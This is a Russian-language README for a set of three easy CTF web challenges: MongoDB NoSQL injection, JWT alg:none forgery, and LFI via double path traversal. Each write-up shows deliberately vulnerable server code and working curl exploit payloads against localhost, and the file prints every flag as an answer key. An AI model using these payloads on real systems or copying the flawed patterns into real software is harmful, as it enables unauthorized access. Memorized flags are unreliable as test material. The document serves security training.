# Web — лёгкие задания

Три web-задания для CTF со статическими флагами `RCPISS{...}`. У каждого
задания — свой Docker-контейнер, исходники и подробный райтап в папке `files/`.

## Состав

| # | Задание | Уязвимость | Сложность | Флаг |
|---|---------|------------|-----------|------|
| 1 | [Кинотеатр «Ночной сеанс»](files/01-nosql/README.md) | NoSQL-инъекция в MongoDB | Лёгкая | `RCPISS{n0sq1_1nj3ct10n_3asy}` |
| 2 | [Roma's Lounge](files/02-jwt/README.md) | JWT `alg:none` | Лёгкая | `RCPISS{jwt_f0rg3d_4dm1n}` |
| 3 | [Библиотека «Знание»](files/03-lfi/README.md) | LFI / double path traversal | Лёгкая | `RCPISS{d0ubl3_tr4v3rs4l}` |

## Структура репозитория

```text
web/
├── README.md
└── files/
    ├── 01-nosql/   # исходники задания + райтап
    ├── 02-jwt/     # исходники задания + райтап
    └── 03-lfi/     # исходники задания + райтап
```

## Запуск

Каждое задание запускается отдельно:

```bash
cd files/01-nosql && docker compose up --build   # http://localhost:3000
cd files/02-jwt && docker compose up --build     # http://localhost:3001
cd files/03-lfi && docker compose up --build     # http://localhost:8080
```

---

## 1. Кинотеатр «Ночной сеанс» — NoSQL-инъекция

Подпольный онлайн-кинотеатр. Вход только для сотрудников, флаг сервер отдаёт
администратору. В исходнике страницы (Ctrl+U) остался HTML-комментарий с
внутренним API: `POST /login` принимает `username` и `password` в JSON.

Бэкенд кладёт тело запроса прямо в фильтр MongoDB без очистки:

```js
const user = await User.findOne({ username, password });
```

Эксплуатация — оператор `$ne` вместо строк:

```bash
curl -s -X POST http://localhost:3000/login \
  -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}'
```

`findOne` возвращает первого пользователя, подходящего под фильтр, — это
админ `Roma`. Ответ:

```json
{"ok":true,"message":"Добро пожаловать, Roma!","flag":"RCPISS{n0sq1_1nj3ct10n_3asy}"}
```

Альтернативы: `{"$gt":""}`, `{"$regex":".*"}`, а также form-urlencoded
`username[$ne]=x&password[$ne]=x`.

Подробный райтап: [files/01-nosql/README.md](files/01-nosql/README.md)

---

## 2. Roma's Lounge — JWT `alg:none`

Закрытый лаунж. Швейцар выдаёт гостевой JWT, но VIP-зона `/admin` пускает
только администратора. Подсказка для персонала спрятана в HTML-комментарии
страницы: как передавать ключ и чему доверяет швейцар.

Сервер доверяет алгоритму из header. Если указать `"alg":"none"`, подпись не
проверяется вообще — достаточно собрать `header.payload.` с пустой подписью и
подменить payload:

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiUm9tYSIsInJvbGUiOiJhZG1pbiJ9.
```

```bash
curl -s http://localhost:3001/admin \
  -H 'Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiUm9tYSIsInJvbGUiOiJhZG1pbiJ9.'
```

Ответ:

```json
{"message":"Привет, Roma!","flag":"RCPISS{jwt_f0rg3d_4dm1n}"}
```

Подробный райтап: [files/02-jwt/README.md](files/02-jwt/README.md)

---

## 3. Библиотека «Знание» — LFI / double path traversal

Сайт-архив статей. Страницы открываются через `?page=`, но фильтр
`str_replace("../", "", $page)` вырезает `../` **один раз**. Флаг лежит в
`/flag.txt` вне webroot.

Обход — `....//`: после замены `../` на пустую строку остаётся `../`.

```bash
curl -s 'http://localhost:8080/?page=....//....//....//....//flag.txt'
```

Сервер включает `pages/../../../../flag.txt`, то есть `/flag.txt`. Ответ
содержит `RCPISS{d0ubl3_tr4v3rs4l}`.

Подробный райтап: [files/03-lfi/README.md](files/03-lfi/README.md)

---

## Флаги

```text
01-nosql  RCPISS{n0sq1_1nj3ct10n_3asy}
02-jwt    RCPISS{jwt_f0rg3d_4dm1n}
03-lfi    RCPISS{d0ubl3_tr4v3rs4l}
```
